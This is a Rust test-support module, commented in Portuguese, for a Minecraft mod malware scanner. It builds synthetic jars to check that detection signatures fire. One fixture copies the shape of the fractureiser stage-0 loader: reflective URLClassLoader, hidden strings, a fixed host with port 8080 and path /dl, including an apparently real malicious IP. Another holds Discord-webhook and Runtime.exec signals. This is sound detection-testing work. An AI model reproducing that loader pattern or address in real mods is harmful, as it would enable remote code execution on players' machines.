//! Jars sintéticos dos testes, do `cargo xtask fixtures-security` e do `cargo xtask
//! check-signatures`. São montados na memória e não são versionados: um antivírus pode apagar até
//! um jar que só imita o formato do fractureiser (ADR-0300). Nada aqui tem função real.

// Cada teste e exemplo usa uma parte, e fora de `#[test]` falhar com mensagem é o certo.
#![allow(dead_code, unreachable_pub, clippy::expect_used, clippy::panic)]

pub mod classgen;
pub mod zipgen;
pub mod zipraw;

use std::io::{Cursor, Write};

use classgen::ClassGen;
use flate2::Compression;
use flate2::write::DeflateEncoder;
use warden_core::CancellationToken;
use warden_security::rules::{Pattern, Rule};
use warden_security::{
    Finding, IssueKind, JarReport, Level, Origin, Outcome, Reading, ScanLimits, SignatureList,
    scan_jar_bytes,
};
use zip::CompressionMethod;
use zip::write::{SimpleFileOptions, ZipWriter};

pub const MOD_CLASS: &str = "com/exemplo/Mod";
/// Endereço reservado para documentação (RFC 5737): não é de ninguém.
pub const TEST_HOST: &str = "192.0.2.1";
/// Nome que o fractureiser dá ao método injetado.
const STAGE0_METHOD: &str = "_1685f49242dd46ef9c553d8af1a4e0bb";

pub fn jar(entries: &[(&str, &[u8])]) -> Vec<u8> {
    let mut zip = ZipWriter::new(Cursor::new(Vec::new()));
    for (name, content) in entries {
        let nested = name.contains(".jar");
        let method = if nested {
            CompressionMethod::Stored
        } else {
            CompressionMethod::Deflated
        };
        let options = SimpleFileOptions::default().compression_method(method);
        zip.start_file(*name, options).expect("entrada");
        zip.write_all(content).expect("conteúdo");
    }
    zip.finish().expect("zip").into_inner()
}

/// Um mod Fabric com uma classe.
pub fn mod_jar(class: &[u8]) -> Vec<u8> {
    let json = br#"{"schemaVersion":1,"id":"exemplo","version":"1.0.0"}"#;
    jar(&[
        ("fabric.mod.json", json),
        ("com/exemplo/Mod.class", class),
        ("assets/exemplo/icon.png", b"png"),
    ])
}

/// Um mod que leva outro em `META-INF/jars/`.
pub fn nested(inner: &[u8]) -> Vec<u8> {
    let json = br#"{"schemaVersion":1,"id":"fora","version":"1.0.0","jars":[{"file":"META-INF/jars/dentro.jar"}]}"#;
    jar(&[
        ("fabric.mod.json", json),
        ("META-INF/jars/dentro.jar", inner),
    ])
}

/// A classe com o formato do estágio 0 do fractureiser (relatório público, `docs/tech.md`): o
/// `URLClassLoader` por reflexão, tudo em textos montados byte a byte, e um endereço fixo.
pub fn stage0_class(host: &str) -> Vec<u8> {
    ClassGen::new(MOD_CLASS)
        .method("onInitialize")
        .call(MOD_CLASS, STAGE0_METHOD, "()V")
        .method(STAGE0_METHOD)
        .hidden_text("Utility")
        .hidden_text("java.net.URLClassLoader")
        .call_like("java/lang/Class.forName(Ljava/lang/String;)Ljava/lang/Class;")
        .call_like(
            "java/lang/Class.getConstructor([Ljava/lang/Class;)Ljava/lang/reflect/Constructor;",
        )
        .hidden_text("http")
        .hidden_text(host)
        .int(8080)
        .hidden_text("/dl")
        .call_like("java/net/URL.<init>(Ljava/lang/String;Ljava/lang/String;ILjava/lang/String;)V")
        .call_like(
            "java/lang/reflect/Constructor.newInstance([Ljava/lang/Object;)Ljava/lang/Object;",
        )
        .call_like(
            "java/lang/Class.forName(Ljava/lang/String;ZLjava/lang/ClassLoader;)Ljava/lang/Class;",
        )
        .hidden_text("run")
        .call_like(
            "java/lang/Class.getMethod(Ljava/lang/String;[Ljava/lang/Class;)Ljava/lang/reflect/Method;",
        )
        .call_like(
            "java/lang/reflect/Method.invoke(Ljava/lang/Object;[Ljava/lang/Object;)Ljava/lang/Object;",
        )
        .build()
}

/// A mesma classe sem o padrão. Usa um pouco de cada coisa do estágio 0, como um mod comum usaria.
pub fn clean_class() -> Vec<u8> {
    ClassGen::new(MOD_CLASS)
        .method("onInitialize")
        .text("Olá, Warden")
        .hidden_text("utf-8!")
        .text("java.util.List")
        .call_like("java/lang/Class.forName(Ljava/lang/String;)Ljava/lang/Class;")
        .call_like("java/lang/reflect/Method.invoke(Ljava/lang/Object;[Ljava/lang/Object;)Ljava/lang/Object;")
        .text("1.20.1.0")
        .build()
}

/// Os pontos de atenção do CA-T28-04: webhook do Discord, `Runtime.exec` e IP fixo.
pub fn attention_class() -> Vec<u8> {
    ClassGen::new(MOD_CLASS)
        .method("enviar")
        .text("https://discord.com/api/webhooks/000000000000000000/teste-sintetico")
        .text("http://192.0.2.10:8080/dados")
        .method("rodar")
        .call_like("java/lang/Runtime.getRuntime()Ljava/lang/Runtime;")
        .text("echo warden")
        .call_like("java/lang/Runtime.exec(Ljava/lang/String;)Ljava/lang/Process;")
        .build()
}

/// Um jar sem compressão, para quando o teste monta os bytes comprimidos.
pub fn stored_jar(entries: &[(&str, &[u8])]) -> Vec<u8> {
    let mut zip = ZipWriter::new(Cursor::new(Vec::new()));
    for (name, content) in entries {
        let options = SimpleFileOptions::default().compression_method(CompressionMethod::Stored);
        zip.start_file(*name, options).expect("entrada");
        zip.write_all(content).expect("conteúdo");
    }
    zip.finish().expect("zip").into_inner()
}

/// Um jar com tudo no formato comprimido, mas sem ser reduzido: o conteúdo aparece como é. É como os
/// programas de zip guardam o que não diminui.
pub fn jar_unreduced(entries: &[(&str, &[u8])]) -> Vec<u8> {
    let packed: Vec<(&str, Vec<u8>)> = entries
        .iter()
        .map(|(name, content)| {
            let mut encoder = DeflateEncoder::new(Vec::new(), Compression::none());
            encoder.write_all(content).expect("comprimir");
            (*name, encoder.finish().expect("comprimir"))
        })
        .collect();
    let stored: Vec<(&str, &[u8])> = packed.iter().map(|(n, c)| (*n, &c[..])).collect();
    entries.iter().fold(stored_jar(&stored), |zip, (name, _)| {
        zipgen::method(zip, name, 8)
    })
}

/// `content` comprimido e sem fim: o que vier depois ainda é lido como parte dele.
pub fn deflate_open(content: &[u8]) -> Vec<u8> {
    let mut encoder = DeflateEncoder::new(Vec::new(), Compression::default());
    encoder.write_all(content).expect("comprimir");
    encoder.flush().expect("comprimir");
    encoder.get_ref().clone()
}

pub fn scan(jar: &[u8]) -> JarReport {
    scan_with(jar, ScanLimits::default())
}

pub fn scan_with(jar: &[u8], limits: ScanLimits) -> JarReport {
    let list = SignatureList::builtin().expect("lista embutida");
    scan_with_list(jar, list, &limits)
}

pub fn scan_with_list(jar: &[u8], list: &SignatureList, limits: &ScanLimits) -> JarReport {
    scan_jar_bytes(jar, list, limits, &CancellationToken::new()).expect("jar")
}

pub fn found(report: &JarReport) -> &[Finding] {
    report.all_findings()
}

/// O que se mostra de um jar desta origem.
pub fn shown(report: &JarReport, origin: Origin) -> Vec<Finding> {
    match report.outcome(origin) {
        Outcome::Found { findings, .. } => findings,
        Outcome::NothingFound | Outcome::NotFullyRead => Vec::new(),
    }
}

pub fn has_known_signal(report: &JarReport) -> bool {
    let mut findings = found(report).iter();
    findings.any(|finding| finding.level == Level::KnownSignal)
}

/// O que não deu para ler: o tipo e o arquivo.
pub fn issues(report: &JarReport) -> Vec<(IssueKind, String)> {
    let issues = report.reading.issues().iter();
    issues
        .map(|issue| (issue.kind, issue.file.clone().unwrap_or_default()))
        .collect()
}

/// IDs das regras vistas, na ordem dos achados.
pub fn rule_ids(report: &JarReport) -> Vec<&str> {
    found(report).iter().map(|f| f.rule.as_str()).collect()
}

/// Um jar sintético de uma regra da lista.
pub struct Sample {
    pub name: String,
    pub rule: String,
    pub jar: Vec<u8>,
}

/// Os jars de uma regra: um para cada alternativa de cada condição, com a primeira das outras.
/// Vazio para as regras de hash (não há como montar um arquivo com um hash dado).
pub fn samples_of(rule: &Rule) -> Vec<Sample> {
    if !rule.paths.is_empty() {
        let class = clean_class();
        return variants(&rule.paths)
            .iter()
            .enumerate()
            .map(|(index, chosen)| {
                let files: Vec<(&str, &[u8])> =
                    chosen.iter().map(|p| (p.example(), &class[..])).collect();
                sample(rule, index, jar(&files))
            })
            .collect();
    }
    let has_class = !(rule.texts.is_empty()
        && rule.hidden.is_empty()
        && rule.calls.is_empty()
        && rule.sequence.is_empty());
    if !has_class {
        return Vec::new();
    }
    let first = |group: &[Vec<Pattern>]| -> Vec<Pattern> {
        group
            .iter()
            .filter_map(|any| any.first().cloned())
            .collect()
    };
    let calls: Vec<String> = rule
        .calls
        .iter()
        .filter_map(|c| c.first().cloned())
        .collect();
    let mut classes = Vec::new();
    for texts in variants(&rule.texts) {
        classes.push(class_with(rule, &texts, &first(&rule.hidden), &calls));
    }
    for hidden in variants(&rule.hidden) {
        classes.push(class_with(rule, &first(&rule.texts), &hidden, &calls));
    }
    for calls in variants(&rule.calls) {
        classes.push(class_with(
            rule,
            &first(&rule.texts),
            &first(&rule.hidden),
            &calls,
        ));
    }
    if classes.is_empty() {
        classes.push(class_with(rule, &[], &[], &[]));
    }
    classes
        .into_iter()
        .enumerate()
        .map(|(index, class)| sample(rule, index, mod_jar(&class)))
        .collect()
}

fn sample(rule: &Rule, index: usize, jar: Vec<u8>) -> Sample {
    Sample {
        name: format!("{}-{}.jar", rule.id, index + 1),
        rule: rule.id.clone(),
        jar,
    }
}

/// Uma combinação para cada item de cada lista de dentro; nas outras, o primeiro item.
fn variants<T: Clone>(groups: &[Vec<T>]) -> Vec<Vec<T>> {
    let first: Vec<T> = groups.iter().filter_map(|g| g.first().cloned()).collect();
    let mut out = Vec::new();
    for (position, any) in groups.iter().enumerate() {
        // O primeiro item de todas só precisa aparecer uma vez.
        for item in any.iter().skip(usize::from(position > 0)) {
            let mut chosen = first.clone();
            chosen[position] = item.clone();
            out.push(chosen);
        }
    }
    out
}

fn class_with(rule: &Rule, texts: &[Pattern], hidden: &[Pattern], calls: &[String]) -> Vec<u8> {
    let mut class = ClassGen::new(MOD_CLASS).method("executar");
    for text in texts {
        class = class.text(text.example());
    }
    for text in hidden {
        class = class.hidden_text(text.example());
    }
    for call in calls.iter().chain(&rule.sequence) {
        class = class.call_like(call);
    }
    class.build()
}

/// Confere a lista inteira contra os jars sintéticos. Devolve os problemas (vazio: tudo certo) e
/// quantas regras foram testadas com jar.
pub fn check_list(list: &SignatureList) -> (Vec<String>, usize) {
    let mut problems = Vec::new();
    let mut tested = 0;
    let read = |jar: &[u8]| scan_with_list(jar, list, &ScanLimits::default());
    for rule in list.rules() {
        let samples = samples_of(rule);
        tested += usize::from(!samples.is_empty());
        for sample in samples {
            let report = read(&sample.jar);
            if !rule_ids(&report).contains(&sample.rule.as_str()) {
                problems.push(format!(
                    "{}: a regra não casa com o próprio jar",
                    sample.name
                ));
            }
            // Um ponto de atenção sozinho nunca pode parecer um programa malicioso conhecido.
            if rule.level == Level::Attention && has_known_signal(&report) {
                problems.push(format!("{}: gera sinal conhecido", sample.name));
            }
            if report.reading != Reading::Complete {
                problems.push(format!("{}: {:?}", sample.name, report.reading));
            }
        }
    }
    for (name, jar) in clean_samples() {
        let report = read(&jar);
        if report.outcome(Origin::Unofficial) != Outcome::NothingFound {
            problems.push(format!("{name}: {report:?}"));
        }
    }
    (problems, tested)
}

/// Os jars sem nada da lista.
pub fn clean_samples() -> Vec<(&'static str, Vec<u8>)> {
    let clean = mod_jar(&clean_class());
    vec![("limpo-embutido.jar", nested(&clean)), ("limpo.jar", clean)]
}

/// Todos os jars, com o nome de arquivo.
pub fn all_samples(list: &SignatureList) -> Vec<(String, Vec<u8>)> {
    let stage0 = mod_jar(&stage0_class("85.217.144.130"));
    let mut out = vec![
        ("fractureiser-embutido.jar".to_owned(), nested(&stage0)),
        ("fractureiser.jar".to_owned(), stage0),
        (
            "fractureiser-outro-endereco.jar".to_owned(),
            mod_jar(&stage0_class(TEST_HOST)),
        ),
        (
            "pontos-de-atencao.jar".to_owned(),
            mod_jar(&attention_class()),
        ),
    ];
    out.extend(
        clean_samples()
            .into_iter()
            .map(|(n, jar)| (n.to_owned(), jar)),
    );
    let of_rules = list.rules().iter().flat_map(samples_of);
    out.extend(of_rules.map(|sample| (sample.name, sample.jar)));
    out
}
